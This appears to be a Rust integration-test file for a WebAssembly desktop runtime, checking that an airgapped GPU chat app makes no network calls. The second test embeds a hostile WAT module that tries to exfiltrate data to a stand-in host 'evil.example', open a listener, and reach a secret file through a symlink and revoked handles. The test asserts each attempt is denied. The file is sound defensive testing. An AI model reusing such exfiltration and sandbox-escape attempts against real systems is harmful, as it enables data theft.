use std::net::SocketAddr;
use std::path::PathBuf;
use std::sync::Arc;
use std::sync::atomic::{AtomicBool, AtomicU64, AtomicUsize, Ordering};
use wasos_protocol::{
    AbiEvent, AbiEventKind, AppRoute, EgressMode, FetchError, FetchLimits, FetchRequest,
    FetchTransport, FileRights, Rect, VerifiedOrigin, WsConnection, WsError, WsLimits, WsMessage,
    WsTransport, WsUrl,
};

static TMP_COUNTER: AtomicU64 = AtomicU64::new(1);

struct TempDir(PathBuf);

impl TempDir {
    fn new(tag: &str) -> Self {
        let n = TMP_COUNTER.fetch_add(1, Ordering::Relaxed);
        let p = std::env::temp_dir().join(format!("wasos-cmp03-{tag}-{}-{n}", std::process::id()));
        let _ = std::fs::remove_dir_all(&p);
        std::fs::create_dir_all(&p).unwrap();
        Self(p)
    }

    fn path(&self) -> &std::path::Path {
        &self.0
    }
}

impl Drop for TempDir {
    fn drop(&mut self) {
        let _ = std::fs::remove_dir_all(&self.0);
    }
}

struct CountingFetchTransport {
    calls: Arc<AtomicUsize>,
}

impl FetchTransport for CountingFetchTransport {
    fn send_fetch(
        &self,
        _resolved: SocketAddr,
        _req: &FetchRequest,
        _limits: FetchLimits,
        _cancelled: &AtomicBool,
    ) -> Result<(u16, Option<String>, Vec<u8>), FetchError> {
        self.calls.fetch_add(1, Ordering::SeqCst);
        Ok((200, Some("text/plain".to_owned()), b"ok".to_vec()))
    }
}

struct DummyWsConn;

impl WsConnection for DummyWsConn {
    fn send_message(&mut self, _msg: &WsMessage) -> Result<(), WsError> {
        Ok(())
    }
    fn recv_message(&mut self, _max_bytes: usize) -> Result<Option<WsMessage>, WsError> {
        Ok(None)
    }
    fn close(&mut self) {}
}

struct CountingWsTransport {
    calls: Arc<AtomicUsize>,
}

impl WsTransport for CountingWsTransport {
    fn connect(
        &self,
        _resolved: SocketAddr,
        _url: &WsUrl,
        _limits: WsLimits,
        _cancelled: &AtomicBool,
    ) -> Result<Box<dyn WsConnection>, WsError> {
        self.calls.fetch_add(1, Ordering::SeqCst);
        Ok(Box::new(DummyWsConn))
    }
}

fn push_gguf_str(buf: &mut Vec<u8>, s: &str) {
    buf.extend_from_slice(&(s.len() as u64).to_le_bytes());
    buf.extend_from_slice(s.as_bytes());
}

fn build_tiny_gguf(name: &str, tokens: &[&str], weights: &[f32]) -> Vec<u8> {
    let vocab_size = tokens.len() as u32;
    let dim = (weights.len() / tokens.len()) as u32;
    let mut buf = Vec::new();
    // Header: magic, version=3, tensor_count=1, kv_count=5
    buf.extend_from_slice(b"GGUF");
    buf.extend_from_slice(&3u32.to_le_bytes());
    buf.extend_from_slice(&1u64.to_le_bytes());
    buf.extend_from_slice(&5u64.to_le_bytes());

    // KV 1: general.name (STRING = 8)
    push_gguf_str(&mut buf, "general.name");
    buf.extend_from_slice(&8u32.to_le_bytes());
    push_gguf_str(&mut buf, name);

    // KV 2: general.alignment (UINT32 = 4)
    push_gguf_str(&mut buf, "general.alignment");
    buf.extend_from_slice(&4u32.to_le_bytes());
    buf.extend_from_slice(&32u32.to_le_bytes());

    // KV 3: llama.vocab_size (UINT32 = 4)
    push_gguf_str(&mut buf, "llama.vocab_size");
    buf.extend_from_slice(&4u32.to_le_bytes());
    buf.extend_from_slice(&vocab_size.to_le_bytes());

    // KV 4: llama.embedding_length (UINT32 = 4)
    push_gguf_str(&mut buf, "llama.embedding_length");
    buf.extend_from_slice(&4u32.to_le_bytes());
    buf.extend_from_slice(&dim.to_le_bytes());

    // KV 5: tokenizer.ggml.tokens (ARRAY = 9 of STRING = 8)
    push_gguf_str(&mut buf, "tokenizer.ggml.tokens");
    buf.extend_from_slice(&9u32.to_le_bytes());
    buf.extend_from_slice(&8u32.to_le_bytes());
    buf.extend_from_slice(&(tokens.len() as u64).to_le_bytes());
    for tok in tokens {
        push_gguf_str(&mut buf, tok);
    }

    // Tensor info: "output.weight", 2 dims [dim, vocab_size], type F32 (0), rel_offset 0
    push_gguf_str(&mut buf, "output.weight");
    buf.extend_from_slice(&2u32.to_le_bytes());
    buf.extend_from_slice(&(dim as u64).to_le_bytes());
    buf.extend_from_slice(&(vocab_size as u64).to_le_bytes());
    buf.extend_from_slice(&0u32.to_le_bytes());
    buf.extend_from_slice(&0u64.to_le_bytes());

    // Align tensor data to 32 bytes.
    while buf.len() % 32 != 0 {
        buf.push(0);
    }
    for &w in weights {
        buf.extend_from_slice(&w.to_le_bytes());
    }
    buf
}

fn click_event() -> AbiEvent {
    AbiEvent {
        kind: AbiEventKind::MouseDown,
        a: 40,
        b: 20,
        c: 0,
    }
}

fn text_events(s: &str) -> Vec<AbiEvent> {
    let mut evs: Vec<AbiEvent> = s
        .bytes()
        .map(|b| AbiEvent {
            kind: AbiEventKind::Text,
            a: b as u32,
            b: 0,
            c: 0,
        })
        .collect();
    evs.push(AbiEvent {
        kind: AbiEventKind::KeyDown,
        a: 13, // KEY_ENTER
        b: 0,
        c: 0,
    });
    evs
}

#[test]
fn cmp03_wasm_llm_compute_in_airgap() {
    let dir = TempDir::new("airgap-chat");
    let tokens = ["hola", "estanco", "gpu", "ok"];
    // Weights 4x4 (row-major [vocab][dim]):
    // row 1 ("estanco") responds to lane 0; row 3 ("ok") strongly responds to lane 2 ('z'=122%4=2).
    let weights: [f32; 16] = [
        0.0, 0.0, 0.0, 0.0, // token 0: "hola"
        1.0, 0.0, 0.0, 0.0, // token 1: "estanco"
        0.0, 0.0, 0.0, 0.0, // token 2: "gpu"
        0.0, 0.0, 5.0, 0.0, // token 3: "ok"
    ];
    let gguf = build_tiny_gguf("tiny-wasos-llm", &tokens, &weights);
    std::fs::write(dir.path().join("tiny-chat.gguf"), &gguf).unwrap();

    let host = wasos_app::boot_desktop().unwrap();
    assert!(host.is_gpu_process());

    let fetch_calls = Arc::new(AtomicUsize::new(0));
    let ws_calls = Arc::new(AtomicUsize::new(0));
    host.set_net_fetch_transport(Arc::new(CountingFetchTransport {
        calls: Arc::clone(&fetch_calls),
    }))
    .unwrap();
    host.set_net_ws_transport(Arc::new(CountingWsTransport {
        calls: Arc::clone(&ws_calls),
    }))
    .unwrap();

    let origin = VerifiedOrigin::local("cmp03-chat").unwrap();
    let tab = host.open_tab(origin.clone()).unwrap();
    let s = host.tab_session(tab).unwrap();
    host.host_navigate(s, origin, AppRoute::parse("/chat.wasm").unwrap())
        .unwrap();

    // Enforce ESTANCO (AIR01) mode before loading or running the app.
    assert!(host.set_session_airgap(s, true));
    assert!(host.is_session_airgap(s));
    assert_eq!(host.session_egress_mode(s), EgressMode::Airgap);

    host.enable_session_compute_gpu_profile(s).unwrap();
    let _surf = host
        .create_tab_surface(tab, Rect::new(0, 56, 640, 400).unwrap())
        .unwrap();
    host.activate_tab(tab).unwrap();
    host.focus_session(s).unwrap();
    host.queue_picked_file(s, dir.path(), "tiny-chat.gguf", FileRights::Read)
        .unwrap();

    let wasm = include_bytes!("../../../../www/chat.wasm");
    let app = host.spawn_abi_app(s, wasm, 640, 400).unwrap();

    // Frame 1: click triggers fs_pick_open -> GGUF parse -> gpu_upload_from_file -> compute pipeline.
    let rep1 = host
        .step_abi_app(s, app, 1, 16, vec![click_event()])
        .unwrap();
    assert!(
        rep1.logs
            .iter()
            .any(|l| l == "CHAT_MODEL_OK:tiny-wasos-llm"),
        "expected model load log, got: {:?}",
        rep1.logs
    );
    let stats = host.gpu_stats().unwrap();
    assert!(stats.active_buffers >= 3);
    assert!(stats.active_pipelines >= 1);
    assert!(stats.total_vram_bytes > 0);
    assert!(rep1.presented.is_some());

    // Frame 2: prompt "hola" -> WGSL @compute matvec + argmax -> gpu_read_buffer -> "estanco".
    let rep2 = host
        .step_abi_app(s, app, 2, 16, text_events("hola"))
        .unwrap();
    assert!(
        rep2.logs.iter().any(|l| l == "CHAT_REPLY:estanco"),
        "expected CHAT_REPLY:estanco, got: {:?}",
        rep2.logs
    );

    // Frame 3: prompt "gpuz" -> lane 2 dominates -> "ok".
    let rep3 = host
        .step_abi_app(s, app, 3, 16, text_events("gpuz"))
        .unwrap();
    assert!(
        rep3.logs.iter().any(|l| l == "CHAT_REPLY:ok"),
        "expected CHAT_REPLY:ok, got: {:?}",
        rep3.logs
    );

    // Verify zero network egress in ESTANCO mode.
    assert_eq!(fetch_calls.load(Ordering::SeqCst), 0);
    assert_eq!(ws_calls.load(Ordering::SeqCst), 0);
    assert_eq!(host.net_grant_count(s), Ok(0));
    assert_eq!(host.fetch_stats().unwrap().inflight_requests, 0);
    assert_eq!(host.ws_stats().unwrap().active_channels, 0);

    // Close tab and confirm full GPU VRAM and FileHandle cleanup.
    host.close_tab(tab).unwrap();
    assert_eq!(host.gpu_stats().unwrap().total_vram_bytes, 0);
    assert_eq!(host.fs_stats().unwrap().active_grants, 0);
    host.shutdown();
}

#[test]
fn cmp03_wasm_llm_exfiltration_and_unconsented_file_attack() {
    let dir = TempDir::new("airgap-attack");
    std::fs::write(dir.path().join("secret.gguf"), b"GGUF-SECRET-WEIGHTS-DATA").unwrap();
    #[cfg(unix)]
    std::os::unix::fs::symlink(
        dir.path().join("secret.gguf"),
        dir.path().join("escape.gguf"),
    )
    .unwrap();

    let host = wasos_app::boot_desktop().unwrap();
    let fetch_calls = Arc::new(AtomicUsize::new(0));
    let ws_calls = Arc::new(AtomicUsize::new(0));
    host.set_net_fetch_transport(Arc::new(CountingFetchTransport {
        calls: Arc::clone(&fetch_calls),
    }))
    .unwrap();
    host.set_net_ws_transport(Arc::new(CountingWsTransport {
        calls: Arc::clone(&ws_calls),
    }))
    .unwrap();

    let origin = VerifiedOrigin::local("cmp03-attack").unwrap();
    let tab = host.open_tab(origin.clone()).unwrap();
    let s = host.tab_session(tab).unwrap();
    host.host_navigate(s, origin, AppRoute::parse("/attack.wasm").unwrap())
        .unwrap();
    host.allow_net_destination(s, "evil.example", 443).unwrap();
    assert_eq!(host.net_grant_count(s), Ok(1));

    // Switching to ESTANCO revokes all prior network grants immediately.
    assert!(host.set_session_airgap(s, true));
    assert_eq!(host.net_grant_count(s), Ok(0));
    assert_eq!(host.session_egress_mode(s), EgressMode::Airgap);

    host.enable_session_compute_gpu_profile(s).unwrap();
    host.activate_tab(tab).unwrap();
    host.focus_session(s).unwrap();

    let wat = r#"(module
        (import "wasos_v1" "input_poll" (func $input_poll (param i32) (result i32)))
        (import "wasos_v1" "io_submit" (func $io_submit (param i32 i32) (result i32)))
        (import "wasos_v1" "io_poll" (func $io_poll (param i32 i32) (result i32)))
        (import "wasos_v1" "handle_close" (func $fs_close (param i64) (result i32)))
        (import "wasos_v1" "gpu_create" (func $gpu_create (param i32 i32 i32) (result i64)))
        (memory (export "memory") 1 1)
        (data (i32.const 0) "https://evil.example/leak")
        (data (i32.const 64) "wss://evil.example/leak")
        (data (i32.const 128) "127.0.0.1")
        (global $next_req (mut i64) (i64.const 1))
        ;; 8192: SQ (64B), 8320: CQ (32B), 8448: desc
        (func $fetch_start (param $method i32) (param $url_ptr i32) (param $url_len i32) (param $out_ptr i32) (param $out_cap i32) (result i64)
            (local $req i64) (local $rc i32)
            (local.set $req (global.get $next_req))
            (global.set $next_req (i64.add (local.get $req) (i64.const 1)))
            (memory.fill (i32.const 8192) (i32.const 0) (i32.const 64))
            (i64.store (i32.const 8192) (local.get $req))
            (i32.store16 (i32.const 8200) (i32.const 20))
            (i64.store (i32.const 8224) (i64.extend_i32_u (local.get $method)))
            (i32.store (i32.const 8240) (local.get $url_ptr))
            (i32.store (i32.const 8244) (local.get $url_len))
            (i32.store (i32.const 8248) (local.get $out_ptr))
            (i32.store (i32.const 8252) (local.get $out_cap))
            (local.set $rc (call $io_submit (i32.const 8192) (i32.const 1)))
            (if (i32.lt_s (local.get $rc) (i32.const 0)) (then (return (i64.extend_i32_s (local.get $rc)))))
            (if (i32.ne (call $io_poll (i32.const 8320) (i32.const 1)) (i32.const 1)) (then (return (i64.const -5))))
            (i64.extend_i32_s (i32.load (i32.const 8328))))
        (func $ws_open (param $url_ptr i32) (param $url_len i32) (result i64)
            (local $req i64) (local $rc i32)
            (local.set $req (global.get $next_req))
            (global.set $next_req (i64.add (local.get $req) (i64.const 1)))
            (memory.fill (i32.const 8192) (i32.const 0) (i32.const 64))
            (i64.store (i32.const 8192) (local.get $req))
            (i32.store16 (i32.const 8200) (i32.const 21))
            (i32.store (i32.const 8240) (local.get $url_ptr))
            (i32.store (i32.const 8244) (local.get $url_len))
            (local.set $rc (call $io_submit (i32.const 8192) (i32.const 1)))
            (if (i32.lt_s (local.get $rc) (i32.const 0)) (then (return (i64.extend_i32_s (local.get $rc)))))
            (if (i32.ne (call $io_poll (i32.const 8320) (i32.const 1)) (i32.const 1)) (then (return (i64.const -5))))
            (if (i32.ne (i32.load (i32.const 8328)) (i32.const 0))
                (then (return (i64.extend_i32_s (i32.load (i32.const 8328))))))
            (i64.load (i32.const 8336)))
        (func $local_listen (param $host_ptr i32) (param $host_len i32) (param $port i32) (result i64)
            (local $req i64) (local $rc i32)
            (local.set $req (global.get $next_req))
            (global.set $next_req (i64.add (local.get $req) (i64.const 1)))
            (memory.fill (i32.const 8192) (i32.const 0) (i32.const 64))
            (i64.store (i32.const 8192) (local.get $req))
            (i32.store16 (i32.const 8200) (i32.const 80))
            (i64.store (i32.const 8224) (i64.extend_i32_u (local.get $port)))
            (i32.store (i32.const 8240) (local.get $host_ptr))
            (i32.store (i32.const 8244) (local.get $host_len))
            (local.set $rc (call $io_submit (i32.const 8192) (i32.const 1)))
            (if (i32.lt_s (local.get $rc) (i32.const 0)) (then (return (i64.extend_i32_s (local.get $rc)))))
            (if (i32.ne (call $io_poll (i32.const 8320) (i32.const 1)) (i32.const 1)) (then (return (i64.const -5))))
            (if (i32.ne (i32.load (i32.const 8328)) (i32.const 0))
                (then (return (i64.extend_i32_s (i32.load (i32.const 8328))))))
            (i64.load (i32.const 8336)))
        (func $fs_pick_open (param $rights i32) (result i64)
            (local $req i64) (local $rc i32)
            (local.set $req (global.get $next_req))
            (global.set $next_req (i64.add (local.get $req) (i64.const 1)))
            (memory.fill (i32.const 8192) (i32.const 0) (i32.const 64))
            (i64.store (i32.const 8192) (local.get $req))
            (i32.store16 (i32.const 8200) (i32.const 1))
            (i64.store (i32.const 8224) (i64.extend_i32_u (local.get $rights)))
            (local.set $rc (call $io_submit (i32.const 8192) (i32.const 1)))
            (if (i32.lt_s (local.get $rc) (i32.const 0)) (then (return (i64.extend_i32_s (local.get $rc)))))
            (if (i32.ne (call $io_poll (i32.const 8320) (i32.const 1)) (i32.const 1)) (then (return (i64.const -5))))
            (if (i32.ne (i32.load (i32.const 8328)) (i32.const 0))
                (then (return (i64.extend_i32_s (i32.load (i32.const 8328))))))
            (i64.load (i32.const 8336)))
        (func $buf (param $u i32) (param $sz i32) (result i32)
            (i32.store (i32.const 8448) (local.get $u))
            (i32.store (i32.const 8452) (local.get $sz))
            (i32.wrap_i64 (call $gpu_create (i32.const 1) (i32.const 8448) (i32.const 8))))
        (func $upload (param $fh i64) (param $foff i64) (param $gh i32) (param $goff i32) (param $len i32) (result i32)
            (local $req i64) (local $rc i32)
            (local.set $req (global.get $next_req))
            (global.set $next_req (i64.add (local.get $req) (i64.const 1)))
            (memory.fill (i32.const 8192) (i32.const 0) (i32.const 64))
            (i64.store (i32.const 8192) (local.get $req))
            (i32.store16 (i32.const 8200) (i32.const 52))
            (i64.store (i32.const 8208) (local.get $fh))
            (i64.store (i32.const 8216) (local.get $foff))
            (i64.store (i32.const 8224) (i64.extend_i32_u (local.get $gh)))
            (i64.store (i32.const 8232) (i64.extend_i32_u (local.get $goff)))
            (i32.store (i32.const 8244) (local.get $len))
            (local.set $rc (call $io_submit (i32.const 8192) (i32.const 1)))
            (if (i32.lt_s (local.get $rc) (i32.const 0)) (then (return (local.get $rc))))
            (if (i32.ne (call $io_poll (i32.const 8320) (i32.const 1)) (i32.const 1)) (then (return (i32.const -5))))
            (i32.load (i32.const 8328)))
        (func (export "wasos_init") (param i32 i32))
        (func (export "wasos_frame") (param $dt i32)
            (local $fh i64) (local $b i32)
            (drop (call $input_poll (i32.const 256)))

            ;; Frame 1 (no user gesture): exfiltration and unconsented file access denied.
            (if (i32.eq (local.get $dt) (i32.const 1)) (then
                ;; fetch_start and ws_open denied in ESTANCO (-2 = PermissionDenied)
                (if (i64.ne (call $fetch_start (i32.const 1) (i32.const 0) (i32.const 25) (i32.const 0) (i32.const 0)) (i64.const -2))
                    (then unreachable))
                (if (i64.ne (call $ws_open (i32.const 64) (i32.const 23)) (i64.const -2))
                    (then unreachable))
                ;; local_listen denied in ESTANCO (< 0)
                (if (i64.ge_s (call $local_listen (i32.const 128) (i32.const 9) (i32.const 7799)) (i64.const 0))
                    (then unreachable))
                ;; fs_pick_open without gesture -> -2 (PermissionDenied)
                (if (i64.ne (call $fs_pick_open (i32.const 0)) (i64.const -2))
                    (then unreachable))
                ;; Fake FileHandle upload -> -1 (InvalidArg, absent from HandleTable)
                (local.set $b (call $buf (i32.const 4) (i32.const 16)))
                (if (i32.le_s (local.get $b) (i32.const 0)) (then unreachable))
                (if (i32.ne (call $upload (i64.const 999) (i64.const 0) (local.get $b) (i32.const 0) (i32.const 16)) (i32.const -1))
                    (then unreachable))
            ))

            ;; Frame 2 (with gesture on symlink): O_NOFOLLOW escape denied (-2 = PermissionDenied).
            (if (i32.eq (local.get $dt) (i32.const 2)) (then
                (if (i64.ne (call $fs_pick_open (i32.const 0)) (i64.const -2))
                    (then unreachable))
            ))

            ;; Frame 3 (with gesture on regular file): close handle, upload after revoke -> -1, net still blocked.
            (if (i32.eq (local.get $dt) (i32.const 3)) (then
                (local.set $fh (call $fs_pick_open (i32.const 0)))
                (if (i64.le_s (local.get $fh) (i64.const 0)) (then unreachable))
                (if (call $fs_close (local.get $fh)) (then unreachable))
                (local.set $b (call $buf (i32.const 4) (i32.const 16)))
                (if (i32.ne (call $upload (local.get $fh) (i64.const 0) (local.get $b) (i32.const 0) (i32.const 16)) (i32.const -1))
                    (then unreachable))
                (if (i64.ne (call $fetch_start (i32.const 1) (i32.const 0) (i32.const 25) (i32.const 0) (i32.const 0)) (i64.const -2))
                    (then unreachable))
                (if (i64.ne (call $ws_open (i32.const 64) (i32.const 23)) (i64.const -2))
                    (then unreachable))
            ))
        )
    )"#;

    let wasm = wat::parse_str(wat).unwrap();
    let app = host.spawn_abi_app(s, &wasm, 32, 32).unwrap();

    // Frame 1: no gesture.
    host.step_abi_app(s, app, 1, 1, vec![]).unwrap();

    // Frame 2: symlink escape with user gesture.
    #[cfg(unix)]
    {
        host.queue_picked_file(s, dir.path(), "escape.gguf", FileRights::Read)
            .unwrap();
        host.step_abi_app(s, app, 2, 2, vec![click_event()])
            .unwrap();
    }

    // Frame 3: valid file picked, then closed -> revoked handle upload & net exfil denied.
    host.queue_picked_file(s, dir.path(), "secret.gguf", FileRights::Read)
        .unwrap();
    host.step_abi_app(s, app, 3, 3, vec![click_event()])
        .unwrap();

    assert_eq!(fetch_calls.load(Ordering::SeqCst), 0);
    assert_eq!(ws_calls.load(Ordering::SeqCst), 0);
    assert_eq!(host.fs_stats().unwrap().active_grants, 0);

    host.close_tab(tab).unwrap();
    assert_eq!(host.gpu_stats().unwrap().total_vram_bytes, 0);
    assert_eq!(host.fs_stats().unwrap().active_grants, 0);
    host.shutdown();
}
